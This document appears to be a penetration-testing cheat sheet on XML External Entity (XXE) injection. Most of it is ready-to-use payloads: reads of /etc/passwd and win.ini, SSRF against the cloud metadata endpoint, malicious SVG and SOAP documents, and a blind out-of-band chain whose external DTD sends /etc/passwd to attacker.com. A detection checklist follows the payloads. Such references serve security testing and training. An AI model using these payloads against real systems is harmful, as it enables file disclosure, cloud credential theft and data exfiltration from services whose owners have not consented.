# 🗂️ XML External Entity (XXE) Injection

## Overview

XXE occurs when an XML parser processes external entity references within user-supplied XML. It can lead to file disclosure, SSRF, port scanning, and in some cases RCE.

---

## Basic XXE Payloads

### Read Local File

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root><data>&xxe;</data></root>
```

### Windows File Read

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">
]>
<root>&xxe;</root>
```

---

## SSRF via XXE

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
]>
<root>&xxe;</root>
```

---

## Blind XXE (Out-of-Band)

No output in response — use OOB channel.

```xml
<!-- Trigger a DNS lookup to your server -->
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://YOUR.burpcollaborator.net/">
]>
<root>&xxe;</root>
```

### Blind XXE with External DTD

Host this on your server as `evil.dtd`:

```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % wrap "<!ENTITY &#x25; send SYSTEM 'http://attacker.com/?d=%file;'>">
%wrap;
%send;
```

Then reference it in the payload:

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY % dtd SYSTEM "http://attacker.com/evil.dtd">
  %dtd;
]>
<root/>
```

---

## XXE via File Upload

If the application processes SVG, DOCX, XLSX, or PDF uploads:

```xml
<!-- Malicious SVG -->
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/hostname">
]>
<svg xmlns="http://www.w3.org/2000/svg">
  <text>&xxe;</text>
</svg>
```

---

## XXE in SOAP

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <foo>&xxe;</foo>
  </soap:Body>
</soap:Envelope>
```

---

## XXE via Content-Type Switching

If endpoint accepts JSON, try switching to XML:

```
Content-Type: application/xml
```

Then send XML body with XXE payload.

---

## Finding XXE

Look for:
- XML request bodies
- File uploads (SVG, DOCX, XLSX, PPTX, PDF)
- SOAP API endpoints
- RSS/Atom feed parsers
- `Content-Type: application/xml` or `text/xml`
- GraphQL `multipart/form-data` with XML

---

## Checklist

- [ ] Identify all XML input points
- [ ] Test basic file read (`/etc/passwd`)
- [ ] Test SSRF to internal services
- [ ] Test blind XXE with Burp Collaborator
- [ ] Test file upload inputs for SVG/Office docs
- [ ] Try switching Content-Type to XML on JSON endpoints

---

## References

- [PortSwigger XXE Labs](https://portswigger.net/web-security/xxe)
- [PayloadsAllTheThings - XXE](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XXE%20Injection)
- [HackTricks - XXE](https://book.hacktricks.xyz/pentesting-web/xxe-xee-xml-external-entity)
